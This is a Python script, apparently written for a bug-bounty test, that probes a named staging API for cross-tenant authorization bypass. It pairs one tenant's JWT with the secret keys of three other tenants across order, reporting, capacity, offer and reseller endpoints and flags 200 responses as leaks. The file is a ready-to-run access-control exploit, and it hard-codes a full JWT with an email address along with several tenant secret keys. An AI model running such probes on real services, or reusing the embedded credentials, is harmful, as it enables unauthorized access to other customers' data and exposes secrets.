"""
ELITE METHOD #1 — Cross-Service Authorization Drift (JWT ≠ Tenant Truth)

Hypothesis: One microservice trusts the JWT sub/role, another trusts x-tenantsecretkey,
and they are NOT cryptographically bound.

Target Services:
- ordercenterapi → create / read
- reportingcenterapi → read-heavy, weak checks
- capacitycenterapi → usually trusts upstream

VULNERABLE SIGNAL: 200 OK with foreign tenant data, OR metadata mismatches tenant
"""
import requests
import json
import time

# JWT for tenant 2459 (gauchiiy@intigriti.me)
JWT_TENANT_2459 = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6IkRNaEdmT2NPVDQ3ZUN3ekNOWHZLdGxHa3Q2OEIzTzBRIn0.eyJhdWQiOiJiZDQyNzlkYS03ZWE1LTQ3ZDAtODFlZS04M2U5NzI5YmQ5MTEiLCJleHAiOjE3NzA1Nzk1NjksImlhdCI6MTc3MDU3NTk2OSwiaXNzIjoibG9naW4uc3RhZ2luZy1lbnZpc28uaW8iLCJzdWIiOiI4ODU1Y2U0NS1iNzY0LTRhNDctOGQyYy1lNWIxYjIwZDViMWIiLCJqdGkiOiJmODVmZGIyMS1mM2Y3LTRiZGItYWMyYi05Y2I4MTk0ZmY2MDgiLCJhdXRoZW50aWNhdGlvblR5cGUiOiJQQVNTV09SRCIsInR0eSI6ImlkdCIsImVtYWlsIjoiZ2F1Y2hpaXlAaW50aWdyaXRpLm1lIiwiZW1haWxfdmVyaWZpZWQiOnRydWUsInByZWZlcnJlZF91c2VybmFtZSI6ImdhdWNoaWl5QGludGlncml0aS5tZSIsImF0X2hhc2giOiJpSHJ4Y1Jaa1JqRFBlRnh5UkFQZW9RIiwiY19oYXNoIjoiRE54NXZjc1hUNzZWaURxRnFya3JTUSIsImF1dGhfdGltZSI6MTc3MDU3NTk2OCwic2NvcGUiOiJvcGVuaWQgb2ZmbGluZV9hY2Nlc3MiLCJzaWQiOiI5OGRiNzg2MC1hNmY5LTRlNGQtOTk1My0xZDUyNDFkYWRlYTQiLCJ0aWQiOiI0ZGZiMjJkNi01YWMzLTQ4OTItYmZmMi02YWY2NjYwOGZkZTgiLCJndHkiOlsiYXV0aG9yaXphdGlvbl9jb2RlIl0sImxhc3ROYW1lIjoiVEVTVCIsImN1c3RvbTp0d29mYWN0b3IiOmZhbHNlLCJjdXN0b206c3NvX3RlbmFudGlkIjowLCJjdXN0b206dXNlcmlkIjoiOTE1MyIsImN1c3RvbTpsYW5ndWFnZSI6ImVuIiwiY3VzdG9tOmlkZW50aXR5cHJvdmlkZXJpZCI6MCwiZmlyc3ROYW1lIjoiR0FVQ0hJSVkiLCJjdXN0b206dGVuYW50aWQiOiIyNDU5IiwibmFtZSI6IkdBVUNISUlZIFRFU1QiLCJjdXN0b206cGVybWlzc2lvbnMiOiJcdTAwMDEifQ.MWxiymYIyapqeVqozRWRZ56fq4XZTShoOPRAQuVL2PA"

# Tenant keys
OWN_TENANT_KEY = "0L9t62StCEGkIW5mOu8JvQ=="  # Tenant 2459
FOREIGN_TENANT_KEYS = {
    'amusementpark': 'U4UZXl6SHESlNbYGxlKUFw==',
    'attraction': '5hY6TIlFH0iiJspcTpJDIQ==',
    'zoo': 'vY2qzMQBC0WGJR0E8y+C5A=='
}

BASE = "https://api.staging-enviso.io"

# Target endpoints per service - read-only first to be safe
SERVICES = {
    'ordercenterapi': [
        '/ordercenterapi/v1/orders?page=0&perpage=10',
        '/ordercenterapi/v1/tenantsettings/widget',
        '/ordercenterapi/v1/tenantsettings/visitor',
    ],
    'reportingcenterapi': [
        '/reportingcenterapi/v1/reports',
        '/reportingcenterapi/v1/dashboards',
    ],
    'capacitycenterapi': [
        '/capacitycenterapi/v1/capacities',
        '/capacitycenterapi/v1/configurations',
    ],
    'offercenterapi': [
        '/offercenterapi/v3/offers?page=0&perpage=25&status=1',
        '/offercenterapi/v3/categories',
    ],
    'resellercenterapi': [
        '/resellercenterapi/v1/categories',
        '/resellercenterapi/v1/profiles?onlypartners=true',
        '/resellercenterapi/v1/partnership-requests?status=InDiscussion',
    ],
}

def test_drift(jwt, tenant_key, endpoint, service):
    """Test single endpoint for auth drift"""
    headers = {
        'Authorization': f'Bearer {jwt}',
        'x-tenantsecretkey': tenant_key,
        'Content-Type': 'application/json'
    }
    try:
        resp = requests.get(f'{BASE}{endpoint}', headers=headers, timeout=15)
        return resp.status_code, resp.text
    except Exception as e:
        return 0, str(e)

def main():
    print("=" * 80)
    print("ELITE METHOD #1: CROSS-SERVICE AUTHORIZATION DRIFT TEST")
    print("=" * 80)
    print()
    print("Attack: JWT belongs to Tenant 2459, but we send x-tenantsecretkey for other tenants")
    print("Looking for: 200 OK with data (indicates drift)")
    print()
    
    vulnerabilities = []
    
    for service, endpoints in SERVICES.items():
        print(f"\n{'='*60}")
        print(f"SERVICE: {service}")
        print("=" * 60)
        
        for endpoint in endpoints:
            print(f"\n  Endpoint: {endpoint[:50]}...")
            
            # First test with OWN tenant key (baseline)
            status_own, body_own = test_drift(JWT_TENANT_2459, OWN_TENANT_KEY, endpoint, service)
            print(f"    [BASELINE] Own tenant key: {status_own}")
            
            # Skip if baseline doesn't work
            if status_own not in [200, 201]:
                print(f"    Skipping cross-tenant tests (baseline failed)")
                continue
            
            # Now test with FOREIGN tenant keys
            for tenant_name, foreign_key in FOREIGN_TENANT_KEYS.items():
                status_foreign, body_foreign = test_drift(JWT_TENANT_2459, foreign_key, endpoint, service)
                
                drift_indicator = ""
                if status_foreign == 200:
                    # POTENTIAL VULNERABILITY!
                    drift_indicator = " [!!!] POTENTIAL DRIFT - GOT 200!"
                    vulnerabilities.append({
                        'service': service,
                        'endpoint': endpoint,
                        'foreign_tenant': tenant_name,
                        'response': body_foreign[:500]
                    })
                elif status_foreign == 500:
                    drift_indicator = " (server error - mismatch detected)"
                elif status_foreign in [401, 403]:
                    drift_indicator = " (properly rejected)"
                
                print(f"    [{tenant_name}] Foreign key: {status_foreign}{drift_indicator}")
    
    # Summary
    print("\n" + "=" * 80)
    print("VULNERABILITY SUMMARY")
    print("=" * 80)
    
    if vulnerabilities:
        print(f"\n[CRITICAL] Found {len(vulnerabilities)} potential auth drift vulnerabilities!")
        for v in vulnerabilities:
            print(f"\n  Service: {v['service']}")
            print(f"  Endpoint: {v['endpoint']}")
            print(f"  Foreign Tenant: {v['foreign_tenant']}")
            print(f"  Response Preview: {v['response'][:200]}...")
    else:
        print("\n  No auth drift vulnerabilities detected.")
        print("  All cross-tenant attempts properly rejected with 401/403/500")

if __name__ == '__main__':
    main()
